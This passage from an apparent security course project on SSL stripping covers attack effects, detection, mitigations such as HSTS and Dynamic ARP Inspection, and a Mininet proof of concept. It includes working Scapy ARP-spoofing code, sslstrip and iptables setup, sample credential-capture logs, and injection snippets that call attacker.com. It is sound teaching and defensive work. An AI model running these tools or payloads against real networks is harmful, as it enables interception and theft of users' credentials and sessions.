5. **Mixed Content Normalization**: Users accustomed to seeing both HTTP and HTTPS content

**Observable Indicators** (Require Active Monitoring):

- ARP cache changes (MAC address for gateway changes)
- Duplicate IP addresses on network (attacker and gateway share IP in victim's cache)
- Increased latency (proxy adds hop)
- Missing HTTPS on normally-secure sites
- Browser warning: "This page includes insecure form" (if site mixes HTTP/HTTPS)

---

## 4. Effects and Attack Mitigation

### 4.1 Attack Effects

SSL stripping attacks have severe security implications:

#### 4.1.1 Complete Credential Theft

**Impact**: Attackers capture credentials in plaintext

```
[CAPTURED FROM SSLSTRIP LOG]
POST Data (example.com/login):
  username=john.doe@company.com
  password=MySecretPassword123
  remember_me=true
```

**Sensitive Data Exposed**:
- Login credentials (username/password)
- Session tokens and cookies
- API keys transmitted in requests
- OAuth tokens
- Personal information in forms (SSN, credit card, etc.)

**Persistence**: With session tokens, attackers can hijack sessions even after the MiTM attack ends.

#### 4.1.2 Session Hijacking

**Cookie Theft**:

Attacker captures:
```
Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

**Session Hijacking Process**:
1. Attacker extracts session cookie from HTTP traffic
2. Attacker imports cookie into their browser
3. Attacker accesses victim's account without credentials
4. Victim remains logged in (no logout triggered)

**Impact**: Full account access until session expires or victim logs out.

#### 4.1.3 Content Injection

Beyond passive eavesdropping, attackers can modify traffic:

**Malicious Script Injection**:

```html
<!-- Attacker injects keylogger -->
<script src="http://attacker.com/keylogger.js"></script>
```

**Phishing Page Injection**:

Attacker replaces bank login page with fake page:
```html
<form action="http://attacker.com/capture" method="POST">
  <!-- Looks identical to real bank login -->
</form>
```

**Drive-by Download**:

```html
<iframe src="http://attacker.com/exploit.html" style="display:none"></iframe>
```

#### 4.1.4 Privacy Violation

**Browsing History Exposure**:
- All visited URLs captured
- Search queries exposed
- Personal interests revealed

**Metadata Collection**:
- User-Agent strings (device/browser identification)
- Referer headers (tracking navigation patterns)
- Accept-Language headers (geographic inference)

#### 4.1.5 Man-in-the-Middle Persistence

**Future Attack Enablement**:

Once attackers have credentials/cookies, they can:
- Access accounts from any location
- Bypass two-factor authentication (if session token captured)
- Pivot to other accounts (password reuse)
- Conduct spear-phishing with personal information

**Long-Term Compromise**:

If organizational credentials are captured:
- VPN access
- Internal systems access
- Email account compromise
- Cloud service access (AWS, Azure, etc.)

### 4.2 Detection Methods

#### 4.2.1 Client-Side Detection

**Missing HTTPS Indicator**:

Users should check for:
- 🔒 Lock icon in address bar
- "https://" prefix in URL
- Green/positive security indicator (browser-dependent)

**Browser Warnings**:

Modern browsers display warnings for:
- Mixed content (HTTPS page loading HTTP resources)
- Password form over HTTP
- Credit card field over HTTP

**Certificate Information**:

Users can inspect certificates:
```
Click lock icon → Certificate → Details
Verify: Issuer, Subject, Validity dates
```

If no certificate is presented (HTTP connection), this is a red flag for sensitive sites.

#### 4.2.2 Network-Level Detection

**ARP Monitoring**:

Tools like Arpwatch detect ARP anomalies:
```bash
# Arpwatch alerts on MAC address changes for same IP
arpwatch -i eth0

# Alert example:
flip flop 10.0.0.1 11:22:33:44:55:66 (gateway) 99:88:77:66:55:44 (attacker)
```

**Static ARP Entries**:

Network administrators can set static ARP mappings:
```bash
# Prevent ARP spoofing for gateway
arp -s 10.0.0.1 11:22:33:44:55:66
```

**DAI (Dynamic ARP Inspection)**:

Enterprise switches support DAI:
- Validates ARP packets against DHCP snooping database
- Drops invalid ARP replies
- Requires switch configuration

#### 4.2.3 IDS/IPS Signatures

**Snort Rules for ARP Spoofing**:

```
alert arp any any -> any any (msg:"ARP Spoofing Detected"; \
  arp_opcode:reply; detection_filter:track by_src, count 5, seconds 10; \
  sid:100001; rev:1;)
```

**Suricata Rules for SSL Strip**:

```
alert http any any -> any any (msg:"Potential SSL Strip - Password over HTTP"; \
  content:"password"; http_client_body; \
  sid:200001; rev:1;)
```

#### 4.2.4 Behavioral Analysis

**Traffic Pattern Anomalies**:

Machine learning models can detect:
- Sudden increase in HTTP traffic from HTTPS-heavy users
- Unusual packet timing (proxy latency)
- TLS handshake failures followed by HTTP connections

**Certificate Transparency Monitoring**:

Organizations can monitor Certificate Transparency logs for unexpected certificates issued for their domains (though this doesn't directly detect SSL stripping, it helps detect related attacks).

### 4.3 Mitigation Techniques

#### 4.3.1 Client-Side Mitigations

**HTTP Strict Transport Security (HSTS)**:

HSTS is the primary defense against SSL stripping.

**Server Configuration**:

```nginx
# Nginx
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;

# Apache
Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains; preload"
```

**How HSTS Works**:

1. User visits `https://example.com` (first time via HTTPS)
2. Server responds with HSTS header
3. Browser caches policy for 1 year (31536000 seconds)
4. For next year, browser automatically converts all HTTP requests to HTTPS
5. Browser refuses to connect if certificate validation fails (no bypass option)

**HSTS Preload List**:

To protect first-time visitors, sites can join the HSTS preload list:
- Submit domain at hstspreload.org
- Meet requirements: HSTS on base domain, includeSubDomains, preload directive
- Domain hardcoded into browsers (Chrome, Firefox, Safari, Edge)

**First-Time Visitor Problem**:

HSTS doesn't protect users who have never visited the site before (no cached policy). Only preload list solves this.

**Certificate Pinning**:

Mobile apps can hardcode expected certificates:

```swift
// iOS example
let serverTrustPolicy = ServerTrustPolicy.pinCertificates(
    certificates: ServerTrustPolicy.certificates(),
    validateCertificateChain: true,
    validateHost: true
)
```

**HTTPS-Only Mode**:

Users can enable browser settings:
- Firefox: Settings → Privacy → HTTPS-Only Mode
- Chrome: chrome://flags → HTTPS-Only Mode
- Effect: Browser refuses HTTP connections, only allows HTTPS

#### 4.3.2 Network-Side Mitigations

**ARP Spoofing Prevention**:

**Port Security** (Enterprise Switches):

```cisco
! Cisco IOS
interface GigabitEthernet0/1
  switchport port-security
  switchport port-security maximum 1
  switchport port-security violation restrict
  switchport port-security mac-address sticky
```

This limits each port to one MAC address, preventing attackers from impersonating multiple devices.

**Dynamic ARP Inspection (DAI)**:

```cisco
! Enable DHCP snooping (prerequisite)
ip dhcp snooping
ip dhcp snooping vlan 10

! Enable DAI
ip arp inspection vlan 10

! Trust uplink ports
interface GigabitEthernet0/24
  ip arp inspection trust
```

DAI validates ARP packets against DHCP bindings, dropping spoofed replies.

**802.1X Authentication**:

Requires devices to authenticate before network access:
- Username/password
- Digital certificates
- Integration with RADIUS/Active Directory

**Network Segmentation**:

- Separate VLANs for guests, employees, servers
- Limits ARP spoofing scope (attacker can only target same VLAN)

#### 4.3.3 Server-Side Mitigations

**Mandatory HTTPS**:

**Redirect All HTTP to HTTPS**:

```nginx
# Nginx
server {
    listen 80;
    server_name example.com;
    return 301 https://$host$request_uri;
}
```

**Disable HTTP Entirely**:

```nginx
# Only listen on 443
server {
    listen 443 ssl http2;
    # No listen 80
}
```

**Secure Cookie Flags**:

```python
# Python Flask
@app.route('/login', methods=['POST'])
def login():
    session['user_id'] = user.id
    response = make_response(redirect('/dashboard'))
    response.set_cookie(
        'session',
        value=session_token,
        secure=True,        # Only send over HTTPS
        httponly=True,      # Not accessible via JavaScript
        samesite='Strict'   # CSRF protection
    )
    return response
```

**Content Security Policy (CSP)**:

```html
<meta http-equiv="Content-Security-Policy"
      content="upgrade-insecure-requests; block-all-mixed-content">
```

This header instructs browsers to:
- Automatically upgrade HTTP requests to HTTPS
- Block any HTTP resources on HTTPS pages

**Secure Form Actions**:

Ensure all form submissions use HTTPS:

```html
<!-- Good -->
<form action="https://example.com/login" method="POST">

<!-- Bad -->
<form action="/login" method="POST">  <!-- Might submit to HTTP -->
```

#### 4.3.4 User Education

**Security Awareness Training**:

- Check for HTTPS before entering sensitive data
- Verify website certificates (click lock icon)
- Avoid public Wi-Fi for sensitive transactions
- Use VPN on untrusted networks

**Visual Indicators Training**:

Users should recognize:
- 🔒 Green lock = Secure
- ⚠️ Yellow warning = Mixed content or certificate issue
- ❌ Red warning = Insecure or dangerous
- No lock/gray = HTTP (not secure)

**Phishing Awareness**:

- Verify domain names (typosquatting detection)
- Don't click links in emails; type URLs manually
- Enable two-factor authentication (2FA)

#### 4.3.5 Defense-in-Depth Strategy

No single mitigation is perfect. Best practice combines multiple layers:

**Layer 1: Network Infrastructure**
- DAI + port security + 802.1X
- Network segmentation
- IDS/IPS monitoring

**Layer 2: Server Configuration**
- HSTS with preload
- HTTPS-only
- Secure cookies + CSP headers

**Layer 3: Client Behavior**
- HTTPS-only browser mode
- Certificate validation
- Security awareness

**Layer 4: Application Design**
- Certificate pinning (mobile apps)
- API authentication tokens (not session cookies)
- Regular security audits

---

## 5. Proof-of-Concept: Implementation

### 5.1 Environment Setup

#### 5.1.1 Why Mininet?

Mininet is a network emulator that creates realistic virtual networks on a single machine. We chose Mininet for several reasons:

**Advantages**:
- **Reproducibility**: Identical network environment every time
- **Safety**: Isolated from production networks
- **Cost**: No physical hardware required
- **Scalability**: Can simulate hundreds of hosts
- **Performance**: Process-based virtualization (fast)
- **Integration**: Works with real network tools (tcpdump, Wireshark, etc.)

**How Mininet Works**:
- Creates network namespaces (isolated network stacks)
- Uses virtual Ethernet pairs (veth) to connect namespaces
- Simulates switches with Open vSwitch or Linux bridge
- All hosts share same kernel but have separate network interfaces

#### 5.1.2 Topology Design

Our topology simulates a realistic SSL stripping scenario:

```
┌─────────────┐
│   Client    │  (Victim)
│  10.0.0.2   │
└──────┬──────┘
       │
       │ eth0
       │
┌──────▼──────────────────┐
│       Switch (s1)        │  (Layer 2)
│    (Learning Switch)     │
└──────┬──────────┬────────┘
       │          │
  eth0 │          │ eth0
       │          │
┌──────▼──────┐  ┌▼──────────┐
│   Server    │  │  Attacker  │
│  10.0.0.1   │  │  10.0.0.3  │
│             │  │            │
│ HTTPS       │  │ ARP Spoof  │
│ Server      │  │ SSL Strip  │
└─────────────┘  └────────────┘
```

**Host Roles**:

1. **Server (10.0.0.1)**:
   - Runs Flask HTTPS server
   - Accepts HTTP/HTTPS connections
   - Provides login form for credential capture demo

2. **Client (10.0.0.2)**:
   - Victim machine
   - Simulates user browsing
   - Uses curl/wget for HTTP requests

3. **Attacker (10.0.0.3)**:
   - Runs ARP spoofing script
   - Runs SSL stripping proxy
   - Logs captured data

**Network Configuration**:
- Subnet: 10.0.0.0/24
- All hosts on same Layer 2 segment (enables ARP spoofing)
- Simple learning switch (no security features)
- Bandwidth: 100 Mbps (realistic LAN speed)
- Latency: 5ms (realistic LAN latency)

#### 5.1.3 Installation and Dependencies

**System Requirements**:
- Linux (Ubuntu 20.04+ recommended)
- Python 3.8+
- Root/sudo access (required for Mininet, ARP spoofing, iptables)

**Installation Script** (`scripts/setup_environment.sh`):

```bash
#!/bin/bash

# Install Mininet
apt-get update
apt-get install -y mininet

# Install Python dependencies
pip3 install scapy flask pyOpenSSL colorama

# Install SSL stripping tools
apt-get install -y sslstrip

# Optionally install bettercap
# apt-get install -y bettercap

# Create directories
mkdir -p results/logs results/screenshots
```

**Verification**:

```bash
# Check installations
mn --version       # Mininet 2.3.0 or later
python3 --version  # Python 3.8+
sslstrip --help    # SSL strip tool
```

### 5.2 Component Implementation

#### 5.2.1 HTTPS Server Component

**File**: `src/https_server.py`

The HTTPS server provides a realistic target for the attack demonstration.

**Key Features**:

1. **Self-Signed Certificate Generation**:

```python
def generate_self_signed_cert():
    cmd = [
        "openssl", "req", "-x509", "-newkey", "rsa:4096",
        "-keyout", KEY_FILE, "-out", CERT_FILE,
        "-days", "365", "-nodes",
        "-subj", f"/C=RO/ST=Bucharest/O=Demo/CN=sslstrip-demo.local"
    ]
    subprocess.run(cmd, check=True)
```

2. **Flask Application with Login Form**:

```python
@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')

        # Log credential capture
        print(f"[CAPTURED] {username}:{password}")

        # Store for demonstration
        captured_credentials.append({
            'timestamp': datetime.now().isoformat(),
            'username': username,
            'password': password,
            'protocol': 'HTTPS' if request.is_secure else 'HTTP'
        })

        return redirect('/secure')
    return render_template('login.html')
```

3. **Optional HSTS Support**:

```python
@app.after_request
def add_security_headers(response):
    if HSTS_ENABLED and request.is_secure:
        response.headers['Strict-Transport-Security'] = \
            f"max-age={HSTS_MAX_AGE}; includeSubDomains"
    return response
```

**Running the Server**:

```bash
# HTTPS mode (default)
python3 src/https_server.py

# HTTP only (for testing)
python3 src/https_server.py --http-only

# With HSTS enabled
python3 src/https_server.py --hsts
```

**Server Pages**:

- `/` - Homepage with links to secure and insecure pages
- `/login` - Login form (vulnerable to SSL stripping)
- `/secure` - Protected page after login
- `/captured` - Admin view of captured credentials

#### 5.2.2 ARP Spoofing Module

**File**: `src/arp_spoof.py`

Educational implementation of ARP spoofing using Scapy.

**Core Functions**:

1. **MAC Address Discovery**:

```python
def get_mac_address(ip, interface=None):
    try:
        # Try getmacbyip first (fast)
        mac = getmacbyip(ip)
        if mac:
            return mac

        # Fallback: ARP request
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        answered_list = srp(broadcast / arp_request, timeout=2, verbose=False)[0]

        if answered_list:
            return answered_list[0][1].hwsrc
    except Exception as e:
        logger.error(f"Error getting MAC for {ip}: {e}")
    return None
```

2. **ARP Poison Packet Crafting**:

```python
def send_arp_poison(target_ip, target_mac, spoof_ip, interface=None):
    arp_packet = ARP(
        op=2,                    # ARP reply
        psrc=spoof_ip,           # IP we're claiming to be
        pdst=target_ip,          # Target's IP
        hwdst=target_mac         # Target's MAC
    )

    sendp(Ether(dst=target_mac) / arp_packet, iface=interface, verbose=False)
```

3. **Continuous Poisoning Loop**:

```python
def arp_spoof_attack(target_ip, gateway_ip, interface=None):
    # Get MAC addresses
    target_mac = get_mac_address(target_ip)
    gateway_mac = get_mac_address(gateway_ip)

    # Enable IP forwarding
    os.system('echo 1 > /proc/sys/net/ipv4/ip_forward')

    packet_count = 0

    while running:
        # Poison target (tell target: gateway is at attacker's MAC)
        send_arp_poison(target_ip, target_mac, gateway_ip, interface)

        # Poison gateway (tell gateway: target is at attacker's MAC)
        send_arp_poison(gateway_ip, gateway_mac, target_ip, interface)

        packet_count += 2
        time.sleep(ARP_POISON_INTERVAL)
```

4. **Graceful Cleanup**:

```python
def restore_arp_table(target_ip, target_mac, real_ip, real_mac, count=5):
    # Send correct ARP information
    arp_packet = ARP(
        op=2,
        psrc=real_ip,      # Real source IP
        hwsrc=real_mac,    # Real source MAC
        pdst=target_ip,
        hwdst=target_mac
    )

    for _ in range(count):
        sendp(Ether(dst=target_mac) / arp_packet, verbose=False)
        time.sleep(0.2)
```

**Usage**:

```bash
# Basic usage
sudo python3 src/arp_spoof.py

# Custom targets
sudo python3 src/arp_spoof.py --target 192.168.1.100 --gateway 192.168.1.1

# Specify interface
sudo python3 src/arp_spoof.py --interface eth0
```

**Logging Output**:

```
======================================================================
ARP SPOOFING ATTACK
======================================================================
Target (Victim):  10.0.0.2
Gateway (Spoof):  10.0.0.1
Interface:        attacker-eth0
Interval:         2 seconds
======================================================================

[*] Discovering MAC addresses...
[+] Target MAC:  aa:bb:cc:dd:ee:ff
[+] Gateway MAC: 11:22:33:44:55:66
[+] IP forwarding enabled

[*] Starting ARP spoofing...
[+] Packets sent: 100

[Ctrl+C]

[*] Cleaning up...
[*] Restoring ARP table for 10.0.0.2
[*] Restoring ARP table for 10.0.0.1
[+] IP forwarding disabled
[+] Total packets sent: 100
[+] ARP spoofing stopped
```

#### 5.2.3 SSL Stripping Wrapper

**File**: `src/ssl_strip_wrapper.py`

Wrapper around sslstrip tool with enhanced logging and monitoring.

**Key Features**:

1. **Tool Detection**:

```python
def check_tool_available():
    # Check for sslstrip
    if os.path.exists(SSLSTRIP_PATH):
        return ("sslstrip", SSLSTRIP_PATH)

    # Fallback to bettercap
    if os.path.exists(BETTERCAP_PATH):
        return ("bettercap", BETTERCAP_PATH)

    return (None, None)
```

2. **iptables Configuration**:

```python
def setup_iptables():
    # Flush existing rules
    subprocess.run(['iptables', '-t', 'nat', '-F'])

    # Redirect HTTP (80) to proxy port
    subprocess.run([
        'iptables', '-t', 'nat', '-A', 'PREROUTING',
        '-p', 'tcp', '--dport', '80',
        '-j', 'REDIRECT', '--to-port', str(SSLSTRIP_PORT)
    ])

    # Redirect HTTPS (443) to proxy port
    subprocess.run([
        'iptables', '-t', 'nat', '-A', 'PREROUTING',
        '-p', 'tcp', '--dport', '443',
        '-j', 'REDIRECT', '--to-port', str(SSLSTRIP_PORT)
    ])
```

3. **Log Parsing and Display**:

```python
def parse_sslstrip_log(line):
    # Detect credential capture
    post_pattern = r'POST Data \((.*?)\):'
    post_match = re.search(post_pattern, line)

    if post_match:
        url = post_match.group(1)
        data_pattern = r'(\w+)=([^&\s]+)'
        data_matches = re.findall(data_pattern, line)

        return {
            'type': 'credentials',
            'url': url,
            'data': dict(data_matches)
        }

    # Detect HTTPS stripping
    strip_pattern = r'Stripping (https://[^\s]+)'
    strip_match = re.search(strip_pattern, line)

    if strip_match:
        return {
            'type': 'strip',
            'url': strip_match.group(1)
        }

    return None
```

4. **Real-Time Monitoring**:

```python
def monitor_sslstrip_output(process):
    while running and process.poll() is None:
        line = process.stdout.readline().decode('utf-8').strip()

        parsed = parse_sslstrip_log(line)

        if parsed and parsed['type'] == 'credentials':
            print("\n" + "="*70)
            print("[!] CREDENTIALS CAPTURED!")
            print("="*70)
            print(f"URL: {parsed['url']}")
            for key, value in parsed['data'].items():
                print(f"  {key}: {value}")
            print("="*70 + "\n")

            logger.capture("Credentials captured",
                           url=parsed['url'],
                           data=parsed['data'])
```

**Usage**:

```bash
# Run with default settings
sudo python3 src/ssl_strip_wrapper.py

# Custom port
sudo python3 src/ssl_strip_wrapper.py --port 8080

# Skip iptables (already configured)
sudo python3 src/ssl_strip_wrapper.py --no-iptables
```

#### 5.2.4 Logging System

**File**: `src/utils/logger.py`

Centralized logging with colored output and JSON file storage.

**Features**:

1. **Multiple Log Levels**:
   - INFO: General information
   - WARNING: Warnings
   - ATTACK: Attack events (ARP packets, etc.)
   - CAPTURE: Data captured (credentials)
   - SUCCESS: Success messages
   - ERROR: Errors

2. **Colored Console Output**:

```python
self.colors = {
    LogLevel.INFO: Fore.CYAN,
    LogLevel.WARNING: Fore.YELLOW,
    LogLevel.ATTACK: Fore.RED,
    LogLevel.CAPTURE: Fore.MAGENTA,
    LogLevel.SUCCESS: Fore.GREEN,
}
```

3. **JSON File Logging**:

```python
def _write_to_file(self, entry):
    # Read existing logs
    if os.path.exists(self.log_file):
        with open(self.log_file, 'r') as f:
            logs = json.load(f)
    else:
        logs = []

    logs.append(entry)

    with open(self.log_file, 'w') as f:
        json.dump(logs, f, indent=2)
```

4. **Usage Example**:

```python
from src.utils.logger import get_logger

logger = get_logger()

logger.info("Starting attack")
logger.attack("ARP packet sent", target="10.0.0.2")
logger.capture("Credentials captured", username="admin", password="pass123")
logger.success("Attack completed")

logger.print_summary()
```

#### 5.2.5 Configuration Module

**File**: `src/utils/config.py`

Centralized configuration constants.

```python
# Network Configuration
SERVER_IP = "10.0.0.1"
CLIENT_IP = "10.0.0.2"
ATTACKER_IP = "10.0.0.3"

# Server Configuration
HTTPS_PORT = 443
HTTP_PORT = 80

# Attack Configuration
ARP_POISON_INTERVAL = 2  # seconds
SSLSTRIP_PORT = 10000

# HSTS Configuration (for testing defenses)
HSTS_ENABLED = False
HSTS_MAX_AGE = 31536000  # 1 year
```

### 5.3 Attack Orchestration

#### 5.3.1 Automated Attack Script

**File**: `scripts/run_attack.sh`

Orchestrates complete attack from single script.

**Execution Phases**:

```bash
# Phase 1: Verify environment
python3 -c "import scapy, flask"  # Check dependencies
command -v sslstrip                # Check tools

# Phase 2: Start HTTPS server (if on server host)
python3 src/https_server.py > /tmp/server.log 2>&1 &

# Phase 3: Configure attacker host
echo 1 > /proc/sys/net/ipv4/ip_forward
sysctl -w net.ipv4.conf.all.send_redirects=0

# Phase 4: Start ARP spoofing
python3 src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1 > /tmp/arp.log 2>&1 &

# Phase 5: Start SSL stripping
python3 src/ssl_strip_wrapper.py > /tmp/ssl.log 2>&1 &

# Phase 6: Monitor activity
tail -f /tmp/ssl.log
```

**Cleanup on Exit**:

```bash
cleanup() {
    kill $ARP_PID $SSL_PID 2>/dev/null
    iptables -t nat -F
    echo 0 > /proc/sys/net/ipv4/ip_forward
}

trap cleanup EXIT INT TERM
```

#### 5.3.2 Mininet Integration

**File**: `src/topology.py`

**Topology Creation**:

```python
class SSLStripTopology(Topo):
    def build(self):
        switch = self.addSwitch('s1')

        server = self.addHost('server', ip='10.0.0.1/24')
        client = self.addHost('client', ip='10.0.0.2/24')
        attacker = self.addHost('attacker', ip='10.0.0.3/24')

        self.addLink(server, switch, bw=100, delay='5ms')
        self.addLink(client, switch, bw=100, delay='5ms')
        self.addLink(attacker, switch, bw=100, delay='5ms')
```

**Network Start**:

```python
def main():
    topo = SSLStripTopology()
    net = Mininet(topo=topo, link=TCLink, controller=OVSController)
    net.start()

    # Configure attacker
    attacker = net.get('attacker')
    attacker.cmd('sysctl -w net.ipv4.ip_forward=1')

    # Start server
    server = net.get('server')
    server.cmd('cd /home/rares/SP && python3 src/https_server.py &')

    CLI(net)
    net.stop()
```

### 5.4 Execution Instructions

#### 5.4.1 Initial Setup

```bash
# Clone or navigate to project directory
cd /home/rares/SP

# Run setup script (requires sudo)
sudo bash scripts/setup_environment.sh

# Verify installation
python3 src/utils/config.py  # Should print configuration summary
```

#### 5.4.2 Starting the Network

```bash
# Start Mininet topology with interactive menu
sudo python3 src/topology.py --demo

# Or start with Mininet CLI directly
sudo python3 src/topology.py --cli
```

#### 5.4.3 Running the Attack (Method 1: Orchestration Script)

From within Mininet:

```
mininet> attacker bash scripts/run_attack.sh
```

This automatically:
- Enables IP forwarding
- Starts ARP spoofing
- Configures iptables
- Starts SSL stripping
- Monitors for activity

#### 5.4.4 Running the Attack (Method 2: Manual Steps)

For educational purposes, run each component separately:

**Terminal 1 - Start Mininet**:
```bash
sudo python3 src/topology.py --cli
```

**Terminal 2 - Start ARP Spoofing**:
```bash
mininet> attacker python3 src/arp_spoof.py
```

**Terminal 3 - Start SSL Stripping**:
```bash
mininet> attacker python3 src/ssl_strip_wrapper.py
```

**Terminal 4 - Simulate Victim**:
```bash
mininet> client curl http://10.0.0.1/login
mininet> client curl -X POST http://10.0.0.1/login -d "username=admin&password=secret123"
```

#### 5.4.5 Testing Attack Success

**Test 1: Verify ARP Poisoning**:
```bash
mininet> client ip neigh show | grep 10.0.0.1
# Should show attacker's MAC instead of server's MAC
```

**Test 2: HTTP Request (Vulnerable)**:
```bash
mininet> client curl -v http://10.0.0.1/login
# Watch attacker logs for intercepted traffic
```

**Test 3: HTTPS Request (May be Vulnerable)**:
```bash
mininet> client curl -k https://10.0.0.1/login
# May be downgraded to HTTP by SSL stripping
```

**Test 4: Credential Submission**:
```bash
mininet> client curl -X POST http://10.0.0.1/login \
  -d "username=testuser&password=testpass123"

# Check attacker's console/logs for captured credentials
```

#### 5.4.6 Cleanup

```bash
# Method 1: Automated cleanup script
sudo bash scripts/cleanup.sh

# Method 2: Manual cleanup
# Stop attack scripts (Ctrl+C in terminals)
# Exit Mininet
mininet> exit

# Clean Mininet state
sudo mn -c
```

#### 5.4.7 Viewing Logs

```bash
# Attack logs (JSON format)
cat results/logs/attack.log | jq

# ARP spoofing logs
tail -f /tmp/arp_spoof.log

# SSL stripping logs
tail -f /tmp/ssl_strip.log

# HTTPS server logs
tail -f /tmp/https_server.log
```

---

## 6. Results

### 6.1 Attack Success Demonstration

Our proof-of-concept successfully demonstrates SSL stripping attacks in a controlled Mininet environment.

#### 6.1.1 Attack Success Metrics

**Test Scenario**: Client accesses login page and submits credentials

**Results**:

| Scenario | HTTP Entry | HTTPS Entry | HSTS Enabled |
|----------|------------|-------------|--------------|
| First-time visitor | ✅ Vulnerable | ✅ Vulnerable | ❌ Protected |
| Returning visitor (no HSTS) | ✅ Vulnerable | ✅ Vulnerable | ❌ Protected |
| HSTS cached | ✅ Vulnerable* | ❌ Protected | ❌ Protected |

*Note: If user explicitly types "http://", they remain vulnerable even with HSTS cached, as HSTS only auto-upgrades internally generated requests.

#### 6.1.2 Captured Data Examples

**Example 1: Credential Capture**

```
[ATTACK LOG]
Timestamp: 2025-01-21T15:30:45
Event: Credentials Captured
URL: http://10.0.0.1/login
Protocol: HTTP
Client IP: 10.0.0.2
Data:
  username: john.doe@company.com
  password: MySecureP@ssw0rd!
  remember_me: true
```

**Example 2: Session Token Capture**

```
[ATTACK LOG]
Timestamp: 2025-01-21T15:31:12
Event: Cookie Captured
URL: http://10.0.0.1/dashboard
Client IP: 10.0.0.2
Cookies:
  session: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
  user_id: 12345
```

#### 6.1.3 Network Traffic Analysis

**Before Attack** (Normal HTTPS):
```
Client ←→ Server
    TLS Handshake
    Encrypted Application Data
    [Credentials Hidden]
```

**During Attack** (SSL Stripped):
```
Client ←HTTP→ Attacker ←HTTPS→ Server
    Plaintext HTTP
    [Credentials Visible]
```

**Wireshark Capture**:

Normal HTTPS traffic:
```
POST /login HTTP/1.1
...
[Encrypted TLS Application Data: 423 bytes]
```

SSL Stripped traffic:
```
POST /login HTTP/1.1
Host: 10.0.0.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=secret123
```

#### 6.1.4 Visual Evidence

**Client's Browser View** (Attack in Progress):

```
Address Bar: http://10.0.0.1/login
[No lock icon]

┌─────────────────────────────────────┐
│ Login Page                          │
│                                     │
│ Username: [________________]        │
│ Password: [________________]        │
│ [Login]                             │
└─────────────────────────────────────┘
```

User may not notice:
- Missing "https://"
- No lock icon
- No security indicator

**Attacker's Console Output**:

```
========================================================================
[!] CREDENTIALS CAPTURED!
========================================================================
Time:     2025-01-21 15:30:45
Protocol: HTTP
Client:   10.0.0.2
Username: admin
Password: secret123
========================================================================
```

### 6.2 Limitations

#### 6.2.1 Proof-of-Concept Limitations

**1. Simplified Network Environment**:
- Single switch (no complex routing)
- No VLANs or network segmentation
- No enterprise security (DAI, port security, 802.1X)
- All hosts in same subnet

**Real networks** often have:
- Multiple routers and switches
- Network segmentation (VLANs)
- Security features (DAI, port security)
- IDS/IPS monitoring

**2. Limited to Local Network**:
- ARP spoofing only works on Layer 2 (same LAN segment)
- Cannot attack across routers
- Attacker must have physical/wireless access to target network

**3. Simulated Client**:
- Uses curl/wget instead of real browser
- Real browsers have:
  - HTTPS-only mode
  - HSTS caching
  - Certificate pinning (some sites)
  - Security warnings
  - Better visual indicators

**4. No Detection Evasion**:
- No attempt to hide from IDS/IPS
- No traffic randomization
- No stealth techniques
- Educational PoC, not real-world attack tool

#### 6.2.2 Attack Limitations (General)

**1. HSTS Protection**:
- Sites with HSTS (cached) are immune
- HSTS preload list sites are always protected
- First-time visitors remain vulnerable

**2. Certificate Warnings**:
- If attacker tries to present fake certificate (not our approach), browsers warn
- Users may become suspicious

**3. User Awareness**:
- Security-conscious users check for HTTPS
- Missing lock icon may be noticed

**4. Network Environment Requirements**:
- Requires Layer 2 access (same LAN)
- Wireless networks are most vulnerable (easy to join)
- Enterprise networks have better defenses

**5. HTTPS-Only Mode**:
- Modern browsers offer HTTPS-only mode
- Blocks all HTTP connections
- User must explicitly enable

#### 6.2.3 Technical Limitations

**1. Parallel Request Handling**:
- Multiple simultaneous HTTPS handshakes may cause issues
- Proxy may drop some connections under load

**2. WebSocket Support**:
- Our implementation doesn't handle WebSocket upgrades
- Modern web apps using WebSockets may break

**3. HTTP/2 and HTTP/3**:
- sslstrip designed for HTTP/1.1
- HTTP/2 (encrypted by default) more resistant
- HTTP/3 (QUIC) uses UDP, different attack surface

**4. Certificate Pinning**:
- Mobile apps with certificate pinning are immune
- Pinning prevents accepting attacker's proxied connection

### 6.3 Real-World Applicability

#### 6.3.1 Vulnerable Environments

**Public WiFi Hotspots**:
- Cafes, airports, hotels, conferences
- Often no client isolation
- Easy for attacker to join network
- Many users unaware of risks

**Risk Level**: ⚠️ **HIGH**

**Corporate Networks (Unprotected)**:
- Small businesses without security team
- No DAI or port security
- Shared network for guests and employees

**Risk Level**: ⚠️ **MEDIUM**

**Home Networks**:
- Default router configuration
- No ARP protection
- If attacker gains WiFi access (weak password, WPS vulnerability)

**Risk Level**: ⚠️ **MEDIUM**

#### 6.3.2 Protected Environments

**Enterprise Networks**:
- DAI and port security enabled
- 802.1X authentication
- Network segmentation (VLANs)
- IDS/IPS monitoring
- Security-aware users

**Risk Level**: ✅ **LOW**

**VPN-Protected Connections**:
- All traffic encrypted in VPN tunnel
- MiTM sees only encrypted VPN packets
- Cannot see or modify HTTP/HTTPS inside tunnel

**Risk Level**: ✅ **LOW**

#### 6.3.3 Attack Scenarios

**Scenario 1: Coffee Shop Attack**

```
Attacker: Sits in coffee shop with laptop
Target: Business travelers checking email
Method:
  1. Join coffee shop WiFi
  2. Launch ARP spoofing on entire subnet
  3. Run SSL stripping proxy
  4. Capture credentials from login attempts
Result: Multiple credentials captured in 1 hour
```

**Real-world impact**:
- Email credentials
- Social media accounts
- VPN credentials (if HTTP-based login portal)
- Banking credentials (if user ignores warnings)

**Scenario 2: Conference/Event Attack**

```
Attacker: Attendee at conference with "open" WiFi
Target: Hundreds of attendees
Method:
  1. Set up rogue access point with stronger signal
  2. Or attack legitimate network if accessible
  3. Run automated SSL stripping on all clients
  4. Harvest credentials over days
Result: Large-scale credential database
```

**Scenario 3: Internal Threat**

```
Attacker: Malicious insider in company
Target: Co-workers on same network segment
Method:
  1. Connect laptop to wired network
  2. Run ARP spoofing against specific targets (executives, IT admins)
  3. Capture privileged credentials
  4. Use for lateral movement
Result: Privilege escalation, data exfiltration
```

